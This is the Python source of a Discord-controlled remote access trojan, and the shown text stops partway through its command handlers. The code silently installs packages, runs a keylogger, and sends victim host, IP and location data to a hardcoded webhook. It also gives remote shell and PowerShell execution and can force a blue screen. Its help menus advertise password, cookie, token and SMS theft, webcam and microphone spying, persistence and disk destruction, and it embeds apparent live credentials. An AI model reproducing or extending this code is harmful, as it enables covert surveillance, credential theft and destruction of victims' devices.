#!/usr/bin/env python3
"""
Discord RAT v4.0 - Cross Platform
100+ Commands | Auto-Install | Silent Mode
Works on: Windows 11 / Termux (Android)
"""
import sys,os,subprocess
def install(p):
    try:subprocess.check_call([sys.executable,'-m','pip','install','-q',p],stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
    except:pass
for p in['discord.py','requests','aiohttp','psutil','Pillow','pynput']:
    try:__import__(p.replace('.py','').replace('-','_'))
    except:install(p)
import io,re,json,socket,platform,asyncio,threading,tempfile,shutil,zipfile,base64,hashlib,struct,time,random,string,urllib.request
from datetime import datetime
from pathlib import Path
import discord
from discord.ext import commands
import requests,psutil

# ==================== CONFIGURATION ====================
BOT_TOKEN = "MTQ3MDk1NDA5MDE1NzU3NjM5Ng.GDCqQ5.R6C60PddGFNYiI47wyY5WUawAFq5ZWjfDseXJ4"
COMMAND_CHANNEL_ID = 1466788178915627283
WEBHOOK_URL = "https://discord.com/api/webhooks/1471009648080457848/EutRUCz5L6lNjrod_d23SsOBnRu54tzpXDaPMo6Dv-PxjTcn6T2SV3CRZsiyFmvHv0yd"
PREFIX = "!"
AUTO_KEYLOGGER = True
# ========================================================

class Platform:
    def __init__(self):
        self.system = platform.system().lower()
        self.is_windows = self.system == 'windows'
        self.is_linux = self.system == 'linux'
        self.is_termux = os.path.exists('/data/data/com.termux') or 'TERMUX_VERSION' in os.environ
        self.temp_dir = tempfile.gettempdir()
        self.home_dir = os.path.expanduser('~')
    def get_name(self):
        if self.is_termux: return "Termux (Android)"
        elif self.is_windows: return f"Windows {platform.release()}"
        return self.system
PLATFORM = Platform()

def safe_decode(d):
    if isinstance(d, str): return d
    try: return d.decode('utf-8')
    except: return d.decode('utf-8', errors='ignore')

def format_size(s):
    for u in ['B', 'KB', 'MB', 'GB', 'TB']:
        if s < 1024: return f"{s:.1f} {u}"
        s /= 1024
    return f"{s:.1f} PB"

def run_termux(cmd, timeout=10):
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return r.stdout if r.returncode == 0 else None
    except: return None

def run_cmd(cmd, timeout=60):
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True, timeout=timeout)
        return safe_decode(r.stdout + r.stderr)
    except: return None

# ==================== KEYLOGGER ====================
keylogger_active = False
keylog_buffer = []
keylog_window = ""

def start_keylogger():
    global keylogger_active
    if keylogger_active: return
    keylogger_active = True
    def log():
        global keylog_buffer, keylogger_active, keylog_window
        try:
            from pynput import keyboard
            def on_press(key):
                if not keylogger_active: return False
                try: c = key.char
                except: c = f'[{key.name}]'
                keylog_buffer.append(c)
            with keyboard.Listener(on_press=on_press) as l: l.join()
        except: pass
    threading.Thread(target=log, daemon=True).start()

def stop_keylogger():
    global keylogger_active
    keylogger_active = False

# ==================== INFO STEALER ====================
def collect_info():
    info = {}
    try:
        info['hostname'] = socket.gethostname()
        info['platform'] = PLATFORM.get_name()
        info['arch'] = platform.machine()
        info['processor'] = platform.processor()
        try: info['username'] = os.getlogin()
        except: info['username'] = os.environ.get('USER', os.environ.get('USERNAME', 'Unknown'))
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            info['local_ip'] = s.getsockname()[0]
            s.close()
        except: info['local_ip'] = '127.0.0.1'
        try:
            r = requests.get('http://ip-api.com/json/?fields=66846719', timeout=10).json()
            info['public_ip'] = r.get('query', 'N/A')
            info['country'] = r.get('country', 'N/A')
            info['city'] = r.get('city', 'N/A')
            info['isp'] = r.get('isp', 'N/A')
            info['lat'] = r.get('lat', 'N/A')
            info['lon'] = r.get('lon', 'N/A')
            info['timezone'] = r.get('timezone', 'N/A')
            info['is_vpn'] = r.get('proxy', False) or r.get('hosting', False)
        except: pass
        info['ram_total'] = format_size(psutil.virtual_memory().total)
        info['ram_percent'] = f"{psutil.virtual_memory().percent}%"
        info['cpu_percent'] = f"{psutil.cpu_percent()}%"
        info['cpu_cores'] = psutil.cpu_count()
        try:
            disk = psutil.disk_usage('/' if not PLATFORM.is_windows else 'C:\\')
            info['disk_total'] = format_size(disk.total)
            info['disk_percent'] = f"{disk.percent}%"
        except: pass
        info['python'] = platform.python_version()
        info['boot_time'] = datetime.fromtimestamp(psutil.boot_time()).strftime('%Y-%m-%d %H:%M:%S')
    except: pass
    return info

def send_to_webhook(info):
    try:
        embed = {
            "title": f"🎯 New Victim: {info.get('hostname', 'Unknown')}",
            "color": 0xFF0000,
            "thumbnail": {"url": "https://i.imgur.com/AfFp7pu.png"},
            "fields": [
                {"name": "👤 User", "value": f"`{info.get('username', 'N/A')}`", "inline": True},
                {"name": "💻 Platform", "value": f"`{info.get('platform', 'N/A')}`", "inline": True},
                {"name": "🔧 Arch", "value": f"`{info.get('arch', 'N/A')}`", "inline": True},
                {"name": "🌐 Public IP", "value": f"`{info.get('public_ip', 'N/A')}`", "inline": True},
                {"name": "🔌 Local IP", "value": f"`{info.get('local_ip', 'N/A')}`", "inline": True},
                {"name": "🏢 ISP", "value": f"`{info.get('isp', 'N/A')}`", "inline": True},
                {"name": "📍 Location", "value": f"`{info.get('city', 'N/A')}, {info.get('country', 'N/A')}`", "inline": True},
                {"name": "⏰ Timezone", "value": f"`{info.get('timezone', 'N/A')}`", "inline": True},
                {"name": "🛡️ VPN/Proxy", "value": f"`{info.get('is_vpn', 'N/A')}`", "inline": True},
                {"name": "💾 RAM", "value": f"`{info.get('ram_total', 'N/A')} ({info.get('ram_percent', 'N/A')})`", "inline": True},
                {"name": "💿 Disk", "value": f"`{info.get('disk_total', 'N/A')} ({info.get('disk_percent', 'N/A')})`", "inline": True},
                {"name": "⚡ CPU", "value": f"`{info.get('cpu_cores', 'N/A')} cores ({info.get('cpu_percent', 'N/A')})`", "inline": True},
            ],
            "footer": {"text": f"Boot: {info.get('boot_time', 'N/A')} | Python: {info.get('python', 'N/A')}"},
            "timestamp": datetime.utcnow().isoformat()
        }
        lat, lon = info.get('lat'), info.get('lon')
        if lat and lon:
            embed['fields'].append({"name": "🗺️ Map", "value": f"[Google Maps](https://www.google.com/maps?q={lat},{lon})", "inline": False})
        requests.post(WEBHOOK_URL, json={"embeds": [embed]})
    except: pass

# ==================== BOT SETUP ====================
intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix=PREFIX, intents=intents, help_command=None)

def is_ctrl(ctx): return ctx.channel.id == COMMAND_CHANNEL_ID

# ==================== HELP COMMAND ====================
@bot.command(name='help', aliases=['h', 'commands', 'cmds'])
async def help_cmd(ctx, category: str = None):
    if not is_ctrl(ctx): return
    if category is None:
        embed = discord.Embed(title="🐀 RAT Command Center v4.0", color=0xFF0000)
        embed.description = f"**Platform:** `{PLATFORM.get_name()}`\n**Prefix:** `{PREFIX}`\n\nType `{PREFIX}help <category>` for details."
        embed.add_field(name="📟 System", value="`!help system`\nshell, powershell, sysinfo, processes, kill, shutdown, restart, lock, sleep, logoff, bsod, env, taskmgr, services, drivers, uptime, hostname, whoami", inline=False)
        embed.add_field(name="📷 Surveillance", value="`!help surveillance`\nscreenshot, webcam, backweb, microphone, clipboard, keylogger, screenstream, monitors, activewindow", inline=False)
        embed.add_field(name="📁 Files", value="`!help files`\npwd, cd, ls, tree, download, upload, cat, write, delete, copy, move, search, zip, unzip, size, mkdir, touch, hash, encrypt, decrypt", inline=False)
        embed.add_field(name="📡 Network", value="`!help network`\nipconfig, publicip, ping, portscan, connections, wifipasswords, wifilist, arp, dns, traceroute, downloadurl, netspeed, hosts", inline=False)
        embed.add_field(name="📱 Android", value="`!help android`\nbattery, location, sms, sendsms, contacts, call, calllog, vibrate, toast, notification, torch, brightness, volume, wifiinfo, apps, deviceinfo, sensors, launchapp, media", inline=False)
        embed.add_field(name="🎮 Fun/Troll", value="`!help fun`\nspeak, msgbox, wallpaper, openurl, type, mouse, crazymouse, beep, ejectcd, hidedesktop, hidetaskbar, rotate, matrix, jumpscare, glitch", inline=False)
        embed.add_field(name="🔗 Persistence", value="`!help persistence`\nstartup_add, startup_remove, startup_list, hide, unhide, scheduletask, criticalprocess", inline=False)
        embed.add_field(name="🌐 Browser", value="`!help browser`\npasswords, cookies, history, bookmarks, autofill, discordtokens, extensions", inline=False)
        embed.add_field(name="💣 Destruction", value="`!help destruction`\nforkbomb, fillspace, corruptmbr, deletesystem, overwritefiles", inline=False)
        embed.set_footer(text="⚠️ Use responsibly | Made with ♥")
        await ctx.send(embed=embed)
        return
    
    category = category.lower()
    
    if category == "system":
        await ctx.send("""```
╔════════════════════════════════════════════╗
║           📟 SYSTEM COMMANDS               ║
╠════════════════════════════════════════════╣
║                                            ║
║  !shell <command>                          ║
║  ├─ Execute any shell command              ║
║  ├─ Example: !shell whoami                 ║
║  ├─ Example: !shell dir C:\\Users          ║
║  └─ Example: !shell ls -la /home           ║
║                                            ║
║  !powershell <command>                     ║
║  ├─ Execute PowerShell (Windows)           ║
║  ├─ Example: !powershell Get-Process       ║
║  └─ Example: !powershell Get-NetIPAddress  ║
║                                            ║
║  !sysinfo                                  ║
║  └─ Get detailed system information        ║
║                                            ║
║  !processes [count]                        ║
║  ├─ List running processes                 ║
║  ├─ Example: !processes                    ║
║  └─ Example: !processes 50                 ║
║                                            ║
║  !kill <pid/name>                          ║
║  ├─ Kill process by PID or name            ║
║  ├─ Example: !kill 1234                    ║
║  └─ Example: !kill chrome                  ║
║                                            ║
║  !shutdown [seconds]                       ║
║  ├─ Shutdown computer                      ║
║  └─ Example: !shutdown 60                  ║
║                                            ║
║  !restart [seconds]                        ║
║  └─ Restart computer                       ║
║                                            ║
║  !lock                                     ║
║  └─ Lock screen (Windows)                  ║
║                                            ║
║  !sleep                                    ║
║  └─ Put computer to sleep                  ║
║                                            ║
║  !logoff                                   ║
║  └─ Log off current user                   ║
║                                            ║
║  !bsod                                     ║
║  └─ Trigger Blue Screen (Windows)          ║
║                                            ║
║  !env                                      ║
║  └─ Get environment variables              ║
║                                            ║
║  !services                                 ║
║  └─ List running services                  ║
║                                            ║
║  !drivers                                  ║
║  └─ List installed drivers                 ║
║                                            ║
║  !uptime                                   ║
║  └─ Get system uptime                      ║
║                                            ║
║  !hostname                                 ║
║  └─ Get computer hostname                  ║
║                                            ║
║  !whoami                                   ║
║  └─ Get current user info                  ║
║                                            ║
║  !exit                                     ║
║  └─ Stop the RAT                           ║
║                                            ║
╚════════════════════════════════════════════╝
```""")

    elif category == "surveillance":
        await ctx.send("""```
╔════════════════════════════════════════════╗
║         📷 SURVEILLANCE COMMANDS           ║
╠════════════════════════════════════════════╣
║                                            ║
║  !screenshot                               ║
║  ├─ Take screenshot of screen              ║
║  └─ Aliases: !ss, !screen                  ║
║                                            ║
║  !webcam                                   ║
║  ├─ Take photo with FRONT camera           ║
║  └─ Aliases: !cam, !front                  ║
║                                            ║
║  !backweb                                  ║
║  ├─ Take photo with BACK camera            ║
║  └─ Aliases: !back, !rear                  ║
║                                            ║
║  !microphone <seconds>                     ║
║  ├─ Record audio from mic                  ║
║  ├─ Example: !microphone 10                ║
║  ├─ Example: !mic 30                       ║
║  └─ Aliases: !mic, !record, !audio         ║
║                                            ║
║  !clipboard                                ║
║  ├─ Get clipboard contents                 ║
║  └─ Aliases: !cb, !paste                   ║
║                                            ║
║  !setclipboard <text>                      ║
║  ├─ Set clipboard to text                  ║
║  └─ Example: !setcb Hello World            ║
║                                            ║
║  !keylogger <action>                       ║
║  ├─ Control keylogger                      ║
║  ├─ Actions: start, stop, dump, status     ║
║  ├─ Example: !keylogger start              ║
║  ├─ Example: !keylogger dump               ║
║  └─ Aliases: !kl                           ║
║                                            ║
║  !screenstream <sec> <fps>                 ║
║  ├─ Stream screenshots                     ║
║  └─ Example: !screenstream 30 2            ║
║                                            ║
║  !monitors                                 ║
║  └─ List connected monitors                ║
║                                            ║
║  !activewindow                             ║
║  └─ Get active window title                ║
║                                            ║
╚════════════════════════════════════════════╝
```""")

    elif category == "files":
        await ctx.send("""```
╔════════════════════════════════════════════╗
║            📁 FILE COMMANDS                ║
╠════════════════════════════════════════════╣
║                                            ║
║  !pwd                                      ║
║  └─ Print current directory                ║
║                                            ║
║  !cd <path>                                ║
║  ├─ Change directory                       ║
║  ├─ Example: !cd ~                         ║
║  ├─ Example: !cd /sdcard                   ║
║  └─ Example: !cd C:\\Users                 ║
║                                            ║
║  !ls [path]                                ║
║  ├─ List directory contents                ║
║  └─ Aliases: !dir, !list                   ║
║                                            ║
║  !tree [path] [depth]                      ║
║  ├─ Show directory tree                    ║
║  └─ Example: !tree /sdcard 3               ║
║                                            ║
║  !download <path>                          ║
║  ├─ Download file (max 25MB)               ║
║  ├─ Example: !download /sdcard/photo.jpg   ║
║  └─ Aliases: !dl, !get                     ║
║                                            ║
║  !upload [path]                            ║
║  ├─ Upload file (attach to message)        ║
║  └─ Aliases: !ul, !put                     ║
║                                            ║
║  !cat <path>                               ║
║  ├─ Read file contents                     ║
║  └─ Aliases: !read, !view, !type           ║
║                                            ║
║  !write <path> <content>                   ║
║  ├─ Write to file                          ║
║  └─ Example: !write test.txt Hello         ║
║                                            ║
║  !delete <path>                            ║
║  ├─ Delete file or folder                  ║
║  └─ Aliases: !rm, !del, !remove            ║
║                                            ║
║  !copy <src> <dst>                         ║
║  └─ Copy file or folder                    ║
║                                            ║
║  !move <src> <dst>                         ║
║  └─ Move or rename file                    ║
║                                            ║
║  !search <pattern> [path]                  ║
║  ├─ Search for files                       ║
║  ├─ Example: !search .txt                  ║
║  └─ Example: !search password /home        ║
║                                            ║
║  !zip <output> <files>                     ║
║  └─ Create zip archive                     ║
║                                            ║
║  !unzip <file> [destination]               ║
║  └─ Extract zip archive                    ║
║                                            ║
║  !size <path>                              ║
║  └─ Get file or folder size                ║
║                                            ║
║  !mkdir <path>                             ║
║  └─ Create directory                       ║
║                                            ║
║  !touch <path>                             ║
║  └─ Create empty file                      ║
║                                            ║
║  !hash <path>                              ║
║  └─ Get MD5/SHA256 hash of file            ║
║                                            ║
║  !encrypt <path> <password>                ║
║  └─ Encrypt file with password             ║
║                                            ║
║  !decrypt <path> <password>                ║
║  └─ Decrypt file with password             ║
║                                            ║
╚════════════════════════════════════════════╝
```""")

    elif category == "network":
        await ctx.send("""```
╔════════════════════════════════════════════╗
║           📡 NETWORK COMMANDS              ║
╠════════════════════════════════════════════╣
║                                            ║
║  !ipconfig                                 ║
║  ├─ Get network configuration              ║
║  └─ Aliases: !ifconfig, !ip                ║
║                                            ║
║  !publicip                                 ║
║  ├─ Get public IP + location               ║
║  └─ Aliases: !myip, !whereami              ║
║                                            ║
║  !ping <host> [count]                      ║
║  ├─ Ping a host                            ║
║  ├─ Example: !ping google.com              ║
║  └─ Example: !ping 8.8.8.8 10              ║
║                                            ║
║  !portscan <host> [range]                  ║
║  ├─ Scan ports on target                   ║
║  ├─ Example: !portscan 192.168.1.1         ║
║  └─ Example: !portscan 192.168.1.1 1-1000  ║
║                                            ║
║  !connections                              ║
║  ├─ Show active connections                ║
║  └─ Aliases: !netstat, !conns              ║
║                                            ║
║  !wifipasswords                            ║
║  ├─ Get saved WiFi passwords               ║
║  └─ Windows only                           ║
║                                            ║
║  !wifilist                                 ║
║  └─ List available WiFi networks           ║
║                                            ║
║  !arp                                      ║
║  └─ Show ARP table                         ║
║                                            ║
║  !dns <domain>                             ║
║  ├─ DNS lookup                             ║
║  └─ Example: !dns google.com               ║
║                                            ║
║  !traceroute <host>                        ║
║  ├─ Trace route to host                    ║
║  └─ Aliases: !tracert, !trace              ║
║                                            ║
║  !downloadurl <url> [path]                 ║
║  ├─ Download file from URL                 ║
║  └─ Aliases: !wget, !curl                  ║
║                                            ║
║  !netspeed                                 ║
║  └─ Test internet speed                    ║
║                                            ║
║  !hosts                                    ║
║  └─ View hosts file                        ║
║                                            ║
╚════════════════════════════════════════════╝
```""")

    elif category == "android":
        await ctx.send("""```
╔════════════════════════════════════════════╗
║           📱 ANDROID COMMANDS              ║
║           (Termux Only)                    ║
╠════════════════════════════════════════════╣
║                                            ║
║  !battery                                  ║
║  ├─ Get battery status                     ║
║  └─ Shows: level, status, health, temp     ║
║                                            ║
║  !location [provider]                      ║
║  ├─ Get GPS location                       ║
║  ├─ Providers: gps, network, passive       ║
║  ├─ Example: !location                     ║
║  └─ Example: !location network             ║
║                                            ║
║  !sms [count]                              ║
║  ├─ List SMS messages                      ║
║  ├─ Example: !sms                          ║
║  └─ Example: !sms 50                       ║
║                                            ║
║  !sendsms <number> <message>               ║
║  ├─ Send SMS message                       ║
║  └─ Example: !sendsms +1234567890 Hello    ║
║                                            ║
║  !contacts                                 ║
║  └─ List all contacts                      ║
║                                            ║
║  !call <number>                            ║
║  ├─ Make phone call                        ║
║  └─ Example: !call +1234567890             ║
║                                            ║
║  !calllog [count]                          ║
║  └─ Get call history                       ║
║                                            ║
║  !vibrate [milliseconds]                   ║
║  ├─ Vibrate phone                          ║
║  └─ Example: !vibrate 2000                 ║
║                                            ║
║  !toast <message>                          ║
║  ├─ Show toast message                     ║
║  └─ Example: !toast Hello!                 ║
║                                            ║
║  !notification <title> | <content>         ║
║  ├─ Send notification                      ║
║  └─ Example: !notification Alert | Hello   ║
║                                            ║
║  !torch <on/off>                           ║
║  ├─ Control flashlight                     ║
║  └─ Example: !torch on                     ║
║                                            ║
║  !brightness <0-255>                       ║
║  ├─ Set screen brightness                  ║
║  └─ Example: !brightness 100               ║
║                                            ║
║  !volume <stream> <level>                  ║
║  ├─ Set volume                             ║
║  ├─ Streams: music, ring, alarm            ║
║  └─ Example: !volume music 10              ║
║                                            ║
║  !wifiinfo                                 ║
║  └─ Get WiFi connection info               ║
║                                            ║
║  !apps                                     ║
║  └─ List installed apps                    ║
║                                            ║
║  !deviceinfo                               ║
║  └─ Get device info (brand, model, etc)    ║
║                                            ║
║  !sensors                                  ║
║  └─ List device sensors                    ║
║                                            ║
║  !launchapp <package>                      ║
║  ├─ Launch an app                          ║
║  └─ Example: !launchapp com.whatsapp       ║
║                                            ║
║  !mediaplay / !mediapause / !medianext     ║
║  └─ Control media playback                 ║
║                                            ║
╚════════════════════════════════════════════╝
```""")

    elif category == "fun":
        await ctx.send("""```
╔════════════════════════════════════════════╗
║          🎮 FUN/TROLL COMMANDS             ║
╠════════════════════════════════════════════╣
║                                            ║
║  !speak <text>                             ║
║  ├─ Text to speech                         ║
║  └─ Aliases: !tts, !say                    ║
║                                            ║
║  !msgbox <text>                            ║
║  ├─ Show popup message (Windows)           ║
║  ├─ Use | to separate title                ║
║  └─ Example: !msgbox Warning | Error!      ║
║                                            ║
║  !wallpaper <url>                          ║
║  ├─ Change desktop wallpaper               ║
║  └─ Or attach image to message             ║
║                                            ║
║  !openurl <url>                            ║
║  ├─ Open URL in browser                    ║
║  └─ Example: !openurl https://youtube.com  ║
║                                            ║
║  !type <text>                              ║
║  ├─ Type text on keyboard                  ║
║  └─ Aliases: !typewrite, !keyboard         ║
║                                            ║
║  !mouse <action> [x] [y]                   ║
║  ├─ Control mouse                          ║
║  ├─ Actions: move, click, rightclick, pos  ║
║  ├─ Example: !mouse pos                    ║
║  └─ Example: !mouse move 500 500           ║
║                                            ║
║  !crazymouse <seconds>                     ║
║  └─ Make mouse move randomly               ║
║                                            ║
║  !beep <freq> <duration>                   ║
║  └─ Play beep sound                        ║
║                                            ║
║  !ejectcd                                  ║
║  └─ Eject CD drive                         ║
║                                            ║
║  !hidedesktop                              ║
║  └─ Hide desktop icons                     ║
║                                            ║
║  !showdesktop                              ║
║  └─ Show desktop icons                     ║
║                                            ║
║  !hidetaskbar                              ║
║  └─ Hide taskbar                           ║
║                                            ║
║  !showtaskbar                              ║
║  └─ Show taskbar                           ║
║                                            ║
║  !rotate <degrees>                         ║
║  ├─ Rotate screen                          ║
║  └─ Example: !rotate 180                   ║
║                                            ║
║  !matrix                                   ║
║  └─ Show Matrix rain effect                ║
║                                            ║
║  !jumpscare                                ║
║  └─ Display scary image fullscreen         ║
║                                            ║
║  !glitch <seconds>                         ║
║  └─ Glitch effect on screen                ║
║                                            ║
╚════════════════════════════════════════════╝
```""")

    elif category == "persistence":
        await ctx.send("""```
╔════════════════════════════════════════════╗
║         🔗 PERSISTENCE COMMANDS            ║
╠════════════════════════════════════════════╣
║                                            ║
║  !startup_add [name]                       ║
║  ├─ Add to Windows startup                 ║
║  └─ Example: !startup_add WindowsUpdate    ║
║                                            ║
║  !startup_remove [name]                    ║
║  └─ Remove from startup                    ║
║                                            ║
║  !startup_list                             ║
║  └─ List all startup programs              ║
║                                            ║
║  !hide                                     ║
║  ├─ Hide the RAT file                      ║
║  └─ Sets hidden + system attributes        ║
║                                            ║
║  !unhide                                   ║
║  └─ Unhide the RAT file                    ║
║                                            ║
║  !scheduletask <name> <time>               ║
║  ├─ Create scheduled task                  ║
║  └─ Example: !scheduletask Update 09:00    ║
║                                            ║
║  !criticalprocess                          ║
║  ├─ Make RAT critical process              ║
║  └─ Killing it causes BSOD                 ║
║                                            ║
╚════════════════════════════════════════════╝
```""")

    elif category == "browser":
        await ctx.send("""```
╔════════════════════════════════════════════╗
║          🌐 BROWSER COMMANDS               ║
║          (Windows Only)                    ║
╠════════════════════════════════════════════╣
║                                            ║
║  !passwords [browser]                      ║
║  ├─ Extract saved passwords                ║
║  ├─ Browsers: chrome, edge, brave, firefox ║
║  ├─ Example: !passwords                    ║
║  └─ Example: !passwords chrome             ║
║                                            ║
║  !cookies [browser]                        ║
║  └─ Extract browser cookies                ║
║                                            ║
║  !history [browser] [count]                ║
║  ├─ Get browsing history                   ║
║  └─ Example: !history chrome 100           ║
║                                            ║
║  !bookmarks [browser]                      ║
║  └─ Get browser bookmarks                  ║
║                                            ║
║  !autofill [browser]                       ║
║  └─ Get autofill data                      ║
║                                            ║
║  !discordtokens                            ║
║  ├─ Extract Discord tokens                 ║
║  └─ Searches Discord + browsers            ║
║                                            ║
║  !extensions [browser]                     ║
║  └─ List browser extensions                ║
║                                            ║
╚════════════════════════════════════════════╝
```""")

    elif category == "destruction":
        await ctx.send("""```
╔════════════════════════════════════════════╗
║         💣 DESTRUCTION COMMANDS            ║
║         ⚠️ USE WITH EXTREME CAUTION ⚠️     ║
╠════════════════════════════════════════════╣
║                                            ║
║  !forkbomb                                 ║
║  ├─ Launch fork bomb                       ║
║  └─ ⚠️ Will crash system!                  ║
║                                            ║
║  !fillspace <size_mb>                      ║
║  ├─ Fill disk with junk data               ║
║  └─ Example: !fillspace 1000               ║
║                                            ║
║  !corruptmbr                               ║
║  ├─ Corrupt Master Boot Record             ║
║  └─ ⚠️ UNRECOVERABLE!                      ║
║                                            ║
║  !deletesystem                             ║
║  ├─ Delete system files                    ║
║  └─ ⚠️ UNRECOVERABLE!                      ║
║                                            ║
║  !overwritefiles <path>                    ║
║  ├─ Overwrite all files with garbage       ║
║  └─ ⚠️ UNRECOVERABLE!                      ║
║                                            ║
╚════════════════════════════════════════════╝
```""")
    else:
        await ctx.send(f"Unknown category: `{category}`\nUse `!help` to see all categories.")

# ==================== SYSTEM COMMANDS ====================
@bot.command(name='shell', aliases=['cmd', 'sh', 'exec', 'run', 'terminal'])
async def shell(ctx, *, command: str):
    if not is_ctrl(ctx): return
    try:
        p = await asyncio.create_subprocess_shell(command, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.STDOUT)
        o, _ = await asyncio.wait_for(p.communicate(), timeout=60)
        o = safe_decode(o)
        if len(o) > 1900:
            with open('output.txt', 'w', encoding='utf-8') as f: f.write(o)
            await ctx.send(file=discord.File('output.txt'))
            os.remove('output.txt')
        else: await ctx.send(f"```\n{o if o.strip() else '[No output]'}\n```")
    except asyncio.TimeoutError: await ctx.send("⏰ Timeout (60s)")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='powershell', aliases=['ps'])
async def powershell(ctx, *, command: str):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_windows: await ctx.send("❌ Windows only"); return
    try:
        p = await asyncio.create_subprocess_shell(f'powershell -ExecutionPolicy Bypass -Command "{command}"', stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.STDOUT)
        o, _ = await asyncio.wait_for(p.communicate(), timeout=60)
        o = safe_decode(o)
        if len(o) > 1900:
            with open('ps.txt', 'w', encoding='utf-8') as f: f.write(o)
            await ctx.send(file=discord.File('ps.txt'))
            os.remove('ps.txt')
        else: await ctx.send(f"```powershell\n{o if o.strip() else '[No output]'}\n```")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='sysinfo', aliases=['info', 'system', 'systeminfo'])
async def sysinfo(ctx):
    if not is_ctrl(ctx): return
    try:
        cpu = psutil.cpu_percent(interval=1)
        ram = psutil.virtual_memory()
        disk = psutil.disk_usage('/' if not PLATFORM.is_windows else 'C:\\')
        boot = datetime.fromtimestamp(psutil.boot_time())
        uptime = datetime.now() - boot
        try: user = os.getlogin()
        except: user = os.environ.get('USER', os.environ.get('USERNAME', 'Unknown'))
        net = psutil.net_io_counters()
        e = discord.Embed(title="💻 System Information", color=0x00ff00)
        e.add_field(name="🖥️ Platform", value=f"`{PLATFORM.get_name()}`", inline=True)
        e.add_field(name="🏠 Hostname", value=f"`{socket.gethostname()}`", inline=True)
        e.add_field(name="👤 User", value=f"`{user}`", inline=True)
        e.add_field(name="⚡ CPU", value=f"`{cpu}% ({psutil.cpu_count()} cores)`", inline=True)
        e.add_field(name="💾 RAM", value=f"`{ram.percent}% ({format_size(ram.used)}/{format_size(ram.total)})`", inline=True)
        e.add_field(name="💿 Disk", value=f"`{disk.percent}% ({format_size(disk.used)}/{format_size(disk.total)})`", inline=True)
        e.add_field(name="⏱️ Uptime", value=f"`{str(uptime).split('.')[0]}`", inline=True)
        e.add_field(name="🐍 Python", value=f"`{platform.python_version()}`", inline=True)
        e.add_field(name="🔧 Arch", value=f"`{platform.machine()}`", inline=True)
        e.add_field(name="📤 Net Sent", value=f"`{format_size(net.bytes_sent)}`", inline=True)
        e.add_field(name="📥 Net Recv", value=f"`{format_size(net.bytes_recv)}`", inline=True)
        e.add_field(name="🔌 Boot", value=f"`{boot.strftime('%Y-%m-%d %H:%M')}`", inline=True)
        await ctx.send(embed=e)
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='processes', aliases=['ps_list', 'tasklist', 'procs', 'tasks'])
async def processes(ctx, count: int = 30):
    if not is_ctrl(ctx): return
    try:
        procs = []
        for p in psutil.process_iter(['pid', 'name', 'memory_percent', 'cpu_percent', 'username']):
            try:
                i = p.info
                procs.append({'pid': i['pid'], 'name': (i['name'] or '?')[:25], 'mem': i['memory_percent'] or 0, 'cpu': i['cpu_percent'] or 0, 'user': (i['username'] or '?')[:15]})
            except: continue
        procs.sort(key=lambda x: x['mem'], reverse=True)
        o = f"{'PID':>7} | {'MEM':>6} | {'CPU':>5} | {'USER':>15} | NAME\n" + "-" * 65 + "\n"
        for p in procs[:count]: o += f"{p['pid']:>7} | {p['mem']:>5.1f}% | {p['cpu']:>4.1f}% | {p['user']:>15} | {p['name']}\n"
        if len(o) > 1900:
            with open('procs.txt', 'w') as f: f.write(o)
            await ctx.send(file=discord.File('procs.txt'))
            os.remove('procs.txt')
        else: await ctx.send(f"```\n{o}\n```")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='kill', aliases=['killprocess', 'taskkill', 'terminate'])
async def kill_proc(ctx, identifier: str):
    if not is_ctrl(ctx): return
    try:
        killed = []
        if identifier.isdigit():
            p = psutil.Process(int(identifier))
            killed.append(f"PID {p.pid} ({p.name()})")
            p.terminate()
        else:
            for p in psutil.process_iter(['pid', 'name']):
                try:
                    if identifier.lower() in p.info['name'].lower():
                        p.terminate()
                        killed.append(f"{p.info['name']} (PID {p.info['pid']})")
                except: pass
        if killed: await ctx.send("✅ Killed:\n" + "\n".join(f"• {k}" for k in killed[:10]))
        else: await ctx.send("❌ No match")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='shutdown')
async def shutdown(ctx, delay: int = 0):
    if not is_ctrl(ctx): return
    await ctx.send(f"⚠️ Shutting down in {delay}s...")
    if PLATFORM.is_windows: os.system(f"shutdown /s /t {delay}")
    else: os.system("shutdown -h now" if delay == 0 else f"shutdown -h +{delay // 60}")

@bot.command(name='restart', aliases=['reboot'])
async def restart(ctx, delay: int = 0):
    if not is_ctrl(ctx): return
    await ctx.send(f"⚠️ Restarting in {delay}s...")
    if PLATFORM.is_windows: os.system(f"shutdown /r /t {delay}")
    else: os.system("shutdown -r now")

@bot.command(name='lock')
async def lock(ctx):
    if not is_ctrl(ctx): return
    if PLATFORM.is_windows:
        import ctypes
        ctypes.windll.user32.LockWorkStation()
        await ctx.send("🔒 Locked")
    else: await ctx.send("❌ Windows only")

@bot.command(name='sleep', aliases=['standby'])
async def sleep_pc(ctx):
    if not is_ctrl(ctx): return
    if PLATFORM.is_windows:
        os.system("rundll32.exe powrprof.dll,SetSuspendState 0,1,0")
        await ctx.send("😴 Sleep mode")
    else: await ctx.send("❌ Windows only")

@bot.command(name='logoff', aliases=['logout'])
async def logoff(ctx):
    if not is_ctrl(ctx): return
    if PLATFORM.is_windows:
        os.system("shutdown /l")
        await ctx.send("👋 Logging off")
    else: await ctx.send("❌ Windows only")

@bot.command(name='bsod', aliases=['bluescreen'])
async def bsod(ctx):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_windows: await ctx.send("❌ Windows only"); return
    try:
        import ctypes
        await ctx.send("💀 Triggering BSOD...")
        ctypes.windll.ntdll.RtlAdjustPrivilege(19, 1, 0, ctypes.byref(ctypes.c_bool()))
        ctypes.windll.ntdll.NtRaiseHardError(0xC0000022, 0, 0, 0, 6, ctypes.byref(ctypes.c_ulong()))
    except: os.system('taskkill /F /IM svchost.exe')

@bot.command(name='env', aliases=['environ', 'environment'])
async def env_vars(ctx):
